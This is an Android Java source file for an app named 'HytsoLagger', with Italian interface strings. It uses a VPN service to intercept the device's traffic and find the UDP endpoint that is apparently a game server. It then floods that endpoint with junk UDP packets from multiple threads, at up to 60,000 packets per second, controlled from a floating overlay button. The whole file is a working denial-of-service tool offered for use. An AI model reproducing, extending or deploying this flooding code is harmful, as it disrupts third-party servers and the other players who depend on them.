package com.venice.lagger;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.net.VpnService;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.ParcelFileDescriptor;
import android.provider.Settings;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.LinearLayout;
import android.widget.TextView;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.PrintWriter;
import java.io.StringWriter;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.util.Arrays;
import java.util.Map;
import java.util.Random;
import java.util.concurrent.ConcurrentHashMap;

public class OverlayService extends VpnService {
    private final Handler main = new Handler(Looper.getMainLooper());
    private final Object wlock = new Object();
    private final Map<String, DatagramSocket> socks = new ConcurrentHashMap<>();
    private final Map<String, Flow> flows = new ConcurrentHashMap<>();
    private final Map<String, Integer> hits = new ConcurrentHashMap<>();
    private WindowManager wm;
    private TextView fab;
    private TextView info;
    private WindowManager.LayoutParams lp;
    private ParcelFileDescriptor tun;
    private FileOutputStream tout;
    private volatile boolean running = false;
    private volatile boolean up = false;
    private volatile boolean auto = true;
    private volatile InetSocketAddress tgt;
    private volatile String pendingKey = null;
    private volatile long pendingAt = 0;
    private volatile long lastStop = 0;
    private volatile long uPkts = 0;
    private volatile long rPkts = 0;
    private volatile long lastReply = 0;
    private int level = 2;
    private static final String[] NAMES = {"SOFT", "MED", "HARD"};
    private static final int[] PPS = {8000, 25000, 60000};
    private static final int[] ON = {600, 1000, 2500};
    private static final int[] OFF = {200, 150, 400};
    private static final int[] MAXSZ = {500, 1000, 1472};
    private static final int[] THREADS = {3, 6, 8};

    static class Flow {
        Socket s;
        long seq;
        long ack;
    }

    @Override public IBinder onBind(Intent i) { return null; }

    @Override public int onStartCommand(Intent i, int f, int s) {
        Thread.setDefaultUncaughtExceptionHandler((th, e) -> {
            try { getSharedPreferences("crash", 0).edit().putString("last", trace(e)).commit(); } catch (Throwable x) { }
            android.os.Process.killProcess(android.os.Process.myPid());
            System.exit(10);
        });
        try {
            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(new NotificationChannel("lag", "HytsoLagger", NotificationManager.IMPORTANCE_LOW));
            Notification n = new Notification.Builder(this, "lag")
                    .setContentTitle("HytsoLagger")
                    .setContentText("Ultra: parte al primo pacchetto")
                    .setSmallIcon(android.R.drawable.sym_def_app_icon)
                    .build();
            try { startForeground(1, n); } catch (Exception e) { }
        } catch (Throwable t) { }
        try { show(); } catch (Throwable t) { }
        try { startTun(); } catch (Throwable t) { }
        return START_STICKY;
    }

    @Override public void onDestroy() {
        running = false;
        up = false;
        try { if (tout != null) tout.close(); } catch (Exception e) { }
        try { if (tun != null) tun.close(); } catch (Exception e) { }
        try { if (wm != null && fab != null && fab.getParent() != null) wm.removeView((View) fab.getParent()); } catch (Exception e) { }
        super.onDestroy();
    }

    private static String trace(Throwable t) {
        StringWriter sw = new StringWriter();
        t.printStackTrace(new PrintWriter(sw));
        return sw.toString();
    }

    private void startTun() {
        if (up) return;
        try {
            Builder b = new Builder();
            b.setSession("HytsoLagger");
            b.addAddress("10.8.0.2", 32);
            b.addRoute("0.0.0.0", 0);
            b.addDnsServer("1.1.1.1");
            b.addDnsServer("8.8.8.8");
            b.setMtu(1500);
            b.setBlocking(true);
            b.addDisallowedApplication(getPackageName());
            tun = b.establish();
            if (tun == null) { info("VPN KO"); return; }
            FileInputStream in = new FileInputStream(tun.getFileDescriptor());
            tout = new FileOutputStream(tun.getFileDescriptor());
            up = true;
            new Thread(() -> loop(in)).start();
            new Thread(() -> {
                while (up) {
                    try { Thread.sleep(1000); } catch (Exception e) { break; }
                    for (Map.Entry<String, Integer> e : hits.entrySet()) {
                        Integer cur = e.getValue();
                        if (cur == null) continue;
                        int v = cur / 2;
                        if (v < 2) hits.remove(e.getKey());
                        else e.setValue(v);
                    }
                }
            }).start();
            new Thread(() -> {
                while (up) {
                    try { Thread.sleep(400); } catch (Exception e) { break; }
                    ui();
                }
            }).start();
            new Thread(this::watch).start();
        } catch (Throwable t) { info("VPN KO"); }
    }

    private int cnt(String key) {
        if (key == null) return 0;
        Integer v = hits.get(key);
        return v == null ? 0 : v;
    }

    private void watch() {
        int hi = 0, lo = 0;
        long started = 0;
        while (up) {
            try { Thread.sleep(60); } catch (Exception e) { break; }
            long now = System.currentTimeMillis();
            String t = best();
            int c = cnt(t);
            if (!auto) {
                hi = 0;
                lo = 0;
                if (running) { running = false; ui(); }
                continue;
            }
            if (!running) {
                boolean cool = now - lastStop > 1500L;
                boolean instant = pendingKey != null && now - pendingAt < 500L && cnt(pendingKey) >= 2;
                if (instant) hi = 3;
                else if (c >= 4) hi++;
                else hi = 0;
                if (hi >= 2 && cool) {
                    hi = 0;
                    lo = 0;
                    pendingKey = null;
                    running = true;
                    started = now;
                    lastReply = now;
                    ui();
                    new Thread(this::flood).start();
                }
            } else {
                if (c < 2) lo++; else lo = 0;
                boolean minDone = now - started > 3000L;
                if ((minDone && lo >= 100) || now - started > 420000L) {
                    lo = 0;
                    running = false;
                    lastStop = now;
                    ui();
                }
            }
        }
    }

    private void loop(FileInputStream in) {
        byte[] buf = new byte[32767];
        while (up) {
            int len;
            try { len = in.read(buf); } catch (Exception e) { break; }
            if (len < 28) continue;
            if (((buf[0] >> 4) & 0xF) != 4) continue;
            int ihl = (buf[0] & 0xF) * 4;
            int proto = buf[9];
            uPkts++;
            try {
                if (proto == 17) udp(buf, len, ihl);
                else if (proto == 6) tcp(buf, len, ihl);
            } catch (Throwable t) { }
        }
    }

    private void udp(byte[] b, int len, int ihl) {
        if (len < ihl + 8) return;
        int sp = u16(b, ihl);
        int dp = u16(b, ihl + 2);
        String sip = ip4(b, 12);
        String dip = ip4(b, 16);
        int pl = len - ihl - 8;
        if (pl <= 0) return;
        String key = dip + ":" + dp;
        if (dp >= 1024 && dp != 1900 && dp != 5353 && dp != 3478 && dp != 3479 && dp != 3480 && dp != 3481) {
            if (!hits.containsKey(key)) {
                pendingKey = key;
                pendingAt = System.currentTimeMillis();
            }
            hits.merge(key, 1, Integer::sum);
        }
        byte[] data = Arrays.copyOfRange(b, ihl + 8, len);
        DatagramSocket ds = socks.get(key);
        if (ds == null) {
            try {
                DatagramSocket n = new DatagramSocket();
                protect(n);
                socks.put(key, n);
                ds = n;
                final DatagramSocket fs = n;
                final String a = sip, c = dip;
                final int p1 = sp, p2 = dp;
                new Thread(() -> reader(fs, a, p1, c, p2)).start();
            } catch (Exception e) { return; }
        }
        try {
            ds.send(new DatagramPacket(data, data.length, InetAddress.getByName(dip), dp));
        } catch (Exception e) { }
    }

    private void reader(DatagramSocket ds, String gip, int gp, String sip, int sp) {
        byte[] r = new byte[32767];
        DatagramPacket p = new DatagramPacket(r, r.length);
        while (up) {
            try { ds.receive(p); } catch (Exception e) { return; }
            rPkts++;
            lastReply = System.currentTimeMillis();
            try { udpReply(sip, sp, gip, gp, Arrays.copyOf(r, p.getLength())); } catch (Throwable t) { }
        }
    }

    private void udpReply(String sip, int sp, String dip, int dp, byte[] data) {
        byte[] pkt = new byte[28 + data.length];
        pkt[0] = 0x45;
        pkt[2] = (byte) ((pkt.length >> 8) & 0xFF);
        pkt[3] = (byte) (pkt.length & 0xFF);
        pkt[8] = 64;
        pkt[9] = 17;
        putIp(pkt, 12, sip);
        putIp(pkt, 16, dip);
        int ck = csum(pkt, 20);
        pkt[10] = (byte) ((ck >> 8) & 0xFF);
        pkt[11] = (byte) (ck & 0xFF);
        pkt[20] = (byte) ((sp >> 8) & 0xFF);
        pkt[21] = (byte) (sp & 0xFF);
        pkt[22] = (byte) ((dp >> 8) & 0xFF);
        pkt[23] = (byte) (dp & 0xFF);
        int ul = 8 + data.length;
        pkt[24] = (byte) ((ul >> 8) & 0xFF);
        pkt[25] = (byte) (ul & 0xFF);
        System.arraycopy(data, 0, pkt, 28, data.length);
        int uc = csumPseudo(pkt, 20, ul, sip, dip, 17);
        pkt[26] = (byte) ((uc >> 8) & 0xFF);
        pkt[27] = (byte) (uc & 0xFF);
        write(pkt);
    }

    private void tcp(byte[] b, int len, int ihl) {
        if (len < ihl + 20) return;
        int sp = u16(b, ihl);
        int dp = u16(b, ihl + 2);
        long cseq = u32(b, ihl + 4);
        int flags = b[ihl + 13] & 0xFF;
        int thl = ((b[ihl + 12] & 0xF0) >> 4) * 4;
        String sip = ip4(b, 12);
        String dip = ip4(b, 16);
        int pl = len - ihl - thl;
        String key = sip + ":" + sp + ">" + dip + ":" + dp;
        Flow f = flows.get(key);

        if ((flags & 0x02) != 0 && f == null) {
            final Flow nf = new Flow();
            nf.seq = 100000L + (long) (Math.random() * 900000000L);
            nf.ack = cseq + 1;
            flows.put(key, nf);
            final String a = sip, c = dip;
            final int p1 = sp, p2 = dp;
            new Thread(() -> {
                try {
                    Socket s = new Socket();
                    protect(s);
                    s.connect(new InetSocketAddress(c, p2), 6000);
                    nf.s = s;
                    writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x12, null);
                    nf.seq++;
                    byte[] r = new byte[16384];
                    InputStream is = s.getInputStream();
                    int n;
                    while ((n = is.read(r)) > 0) {
                        writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x18, Arrays.copyOf(r, n));
                        nf.seq += n;
                    }
                    writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x11, null);
                } catch (Exception e) {
                    writeTcp(c, p2, a, p1, nf.seq, nf.ack, 0x14, null);
                }
            }).start();
            return;
        }
        if (f == null) return;
        if (pl > 0 && f.s != null) {
            try { f.s.getOutputStream().write(b, ihl + thl, pl); } catch (Exception e) { }
            f.ack = cseq + pl;
            writeTcp(dip, dp, sip, sp, f.seq, f.ack, 0x10, null);
        }
        if ((flags & 0x01) != 0 && f.s != null) {
            try { f.s.close(); } catch (Exception e) { }
            flows.remove(key);
        }
    }

    private void writeTcp(String sip, int sp, String dip, int dp, long seq, long ack, int flags, byte[] data) {
        int dl = data == null ? 0 : data.length;
        byte[] pkt = new byte[40 + dl];
        pkt[0] = 0x45;
        pkt[2] = (byte) ((pkt.length >> 8) & 0xFF);
        pkt[3] = (byte) (pkt.length & 0xFF);
        pkt[8] = 64;
        pkt[9] = 6;
        putIp(pkt, 12, sip);
        putIp(pkt, 16, dip);
        int ck = csum(pkt, 20);
        pkt[10] = (byte) ((ck >> 8) & 0xFF);
        pkt[11] = (byte) (ck & 0xFF);
        int t = 20;
        pkt[t] = (byte) ((sp >> 8) & 0xFF);
        pkt[t + 1] = (byte) (sp & 0xFF);
        pkt[t + 2] = (byte) ((dp >> 8) & 0xFF);
        pkt[t + 3] = (byte) (dp & 0xFF);
        putU32(pkt, t + 4, seq);
        putU32(pkt, t + 8, ack);
        pkt[t + 12] = (byte) 0x50;
        pkt[t + 13] = (byte) flags;
        pkt[t + 14] = (byte) 0xFF;
        pkt[t + 15] = (byte) 0xFF;
        if (dl > 0) System.arraycopy(data, 0, pkt, 40, dl);
        int tc = csumPseudo(pkt, 20, 20 + dl, sip, dip, 6);
        pkt[t + 16] = (byte) ((tc >> 8) & 0xFF);
        pkt[t + 17] = (byte) (tc & 0xFF);
        write(pkt);
    }

    private void write(byte[] pkt) {
        try { synchronized (wlock) { tout.write(pkt); } } catch (Exception e) { }
    }

    private void tap() {
        auto = !auto;
        if (!auto) running = false;
        ui();
    }

    private void flood() {
        tgt = null;
        final int th = THREADS[level];
        Thread[] ts = new Thread[th];
        for (int i = 0; i < th; i++) {
            ts[i] = new Thread(this::sender);
            ts[i].start();
        }
        String last = null;
        while (running) {
            try { Thread.sleep(150); } catch (Exception e) { break; }
            String t = best();
            if (t == null) continue;
            if (!t.equals(last)) {
                last = t;
                tgt = parse(t);
                ui();
            }
        }
        for (Thread t : ts) { try { t.join(600); } catch (Exception e) { } }
        running = false;
        ui();
    }

    private InetSocketAddress parse(String key) {
        try {
            int i = key.lastIndexOf(':');
            String h = key.substring(0, i);
            int p = Integer.parseInt(key.substring(i + 1));
            return new InetSocketAddress(InetAddress.getByName(h), p);
        } catch (Exception e) { return null; }
    }

    private void sender() {
        DatagramSocket ds = null;
        try {
            ds = new DatagramSocket();
            protect(ds);
            ds.setSendBufferSize(1 << 20);
            Random rnd = new Random();
            int max = MAXSZ[level];
            int per = Math.max(1, PPS[level] / THREADS[level] / 250);
            while (running) {
                InetSocketAddress a = tgt;
                if (a == null) { Thread.sleep(30); continue; }
                long start = System.currentTimeMillis();
                long end = start + ON[level];
                while (System.currentTimeMillis() < end && running) {
                    int n = (System.currentTimeMillis() - start < 400) ? per * 2 : per;
                    for (int i = 0; i < n; i++) {
                        int sz;
                        if (rnd.nextInt(100) < 65) sz = 90 + rnd.nextInt(260);
                        else sz = 350 + rnd.nextInt(Math.max(1, max - 350));
                        ds.send(new DatagramPacket(new byte[sz], sz, a));
                    }
                    Thread.sleep(4);
                }
                if (!running) break;
                if (OFF[level] > 0) {
                    Thread.sleep(OFF[level]);
                } else if (System.currentTimeMillis() - lastReply > 4000) {
                    Thread.sleep(120);
                }
            }
        } catch (Exception e) {
        } finally {
            if (ds != null) ds.close();
        }
    }

    private String best() {
        String b = null;
        int m = 1;
        for (Map.Entry<String, Integer> e : hits.entrySet()) {
            Integer v = e.getValue();
            if (v != null && v > m) { m = v; b = e.getKey(); }
        }
        return b;
    }

    private void show() {
        if (!Settings.canDrawOverlays(this)) return;
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        LinearLayout box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setGravity(Gravity.CENTER_HORIZONTAL);

        fab = new TextView(this);
        fab.setTextColor(Color.WHITE);
        fab.setTextSize(17f);
        fab.setGravity(Gravity.CENTER);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(Color.parseColor("#8E24AA"));
        bg.setCornerRadius(90f);
        bg.setStroke(6, Color.WHITE);
        fab.setBackground(bg);
        box.addView(fab, new LinearLayout.LayoutParams(170, 170));

        info = new TextView(this);
        info.setTextColor(Color.WHITE);
        info.setTextSize(11f);
        info.setGravity(Gravity.CENTER);
        GradientDrawable ib = new GradientDrawable();
        ib.setColor(Color.parseColor("#CC000000"));
        ib.setCornerRadius(12f);
        info.setBackground(ib);
        info.setPadding(10, 4, 10, 4);
        LinearLayout.LayoutParams ilp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT);
        ilp.topMargin = 8;
        box.addView(info, ilp);

        lp = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.WRAP_CONTENT,
                WindowManager.LayoutParams.WRAP_CONTENT,
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE, PixelFormat.TRANSLUCENT);
        lp.gravity = Gravity.TOP | Gravity.START;
        lp.x = 30;
        lp.y = 350;

        fab.setOnTouchListener(new View.OnTouchListener() {
            float dx, dy;
            int sx, sy;
            long t0;
            boolean moved;

            @Override public boolean onTouch(View v, MotionEvent e) {
                switch (e.getActionMasked()) {
                    case MotionEvent.ACTION_DOWN:
                        dx = lp.x - e.getRawX();
                        dy = lp.y - e.getRawY();
                        sx = (int) e.getRawX();
                        sy = (int) e.getRawY();
                        t0 = System.currentTimeMillis();
                        moved = false;
                        return true;
                    case MotionEvent.ACTION_MOVE:
                        if (Math.abs(e.getRawX() - sx) > 20 || Math.abs(e.getRawY() - sy) > 20) moved = true;
                        if (moved) {
                            lp.x = (int) (e.getRawX() + dx);
                            lp.y = (int) (e.getRawY() + dy);
                            try { wm.updateViewLayout((View) fab.getParent(), lp); } catch (Exception ex) { }
                        }
                        return true;
                    case MotionEvent.ACTION_UP:
                        if (!moved) {
                            if (System.currentTimeMillis() - t0 > 600) {
                                level = (level + 1) % 3;
                                ui();
                            } else {
                                tap();
                            }
                        }
                        return true;
                }
                return false;
            }
        });

        wm.addView(box, lp);
        ui();
    }

    private void ui() {
        main.post(() -> {
            try {
                if (fab == null || info == null) return;
                fab.setText(!auto ? "OFF" : (running ? "LAG" : "AUTO"));
                GradientDrawable bg = new GradientDrawable();
                bg.setColor(Color.parseColor(!auto ? "#616161" : (running ? "#C62828" : "#8E24AA")));
                bg.setCornerRadius(90f);
                bg.setStroke(6, Color.WHITE);
                fab.setBackground(bg);
                String t = best();
                info.setText(NAMES[level] + " · " + (t == null ? "attesa partita" : t) + "\nU" + uPkts + " R" + rPkts);
            } catch (Throwable t) { }
        });
    }

    private void info(String s) {
        main.post(() -> { try { if (info != null) info.setText(s); } catch (Throwable t) { } });
    }

    private static int u16(byte[] b, int o) { return ((b[o] & 0xFF) << 8) | (b[o + 1] & 0xFF); }

    private static long u32(byte[] b, int o) {
        return ((long) (b[o] & 0xFF) << 24) | ((b[o + 1] & 0xFF) << 16) | ((b[o + 2] & 0xFF) << 8) | (b[o + 3] & 0xFF);
    }

    private static void putU32(byte[] b, int o, long v) {
        b[o] = (byte) (v >> 24);
        b[o + 1] = (byte) (v >> 16);
        b[o + 2] = (byte) (v >> 8);
        b[o + 3] = (byte) v;
    }

    private static String ip4(byte[] b, int o) {
        return (b[o] & 0xFF) + "." + (b[o + 1] & 0xFF) + "." + (b[o + 2] & 0xFF) + "." + (b[o + 3] & 0xFF);
    }

    private static void putIp(byte[] b, int o, String s) {
        String[] p = s.split("\\.");
        for (int i = 0; i < 4; i++) b[o + i] = (byte) Integer.parseInt(p[i]);
    }

    private static int csum(byte[] b, int len) {
        long sum = 0;
        for (int i = 0; i < len; i += 2) {
            sum += ((b[i] & 0xFF) << 8) | (i + 1 < len ? (b[i + 1] & 0xFF) : 0);
        }
        while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
        return (int) (~sum & 0xFFFF);
    }

    private static int csumPseudo(byte[] pkt, int off, int len, String sip, String dip, int proto) {
        long sum = 0;
        for (int i = 12; i < 20; i += 2) sum += u16(pkt, i);
        sum += proto;
        sum += len;
        for (int i = off; i < off + len; i += 2) {
            int hi = pkt[i] & 0xFF;
            int lo = (i + 1 < off + len) ? (pkt[i + 1] & 0xFF) : 0;
            sum += (hi << 8) | lo;
        }
        while ((sum >> 16) != 0) sum = (sum & 0xFFFF) + (sum >> 16);
        return (int) (~sum & 0xFFFF);
    }
}
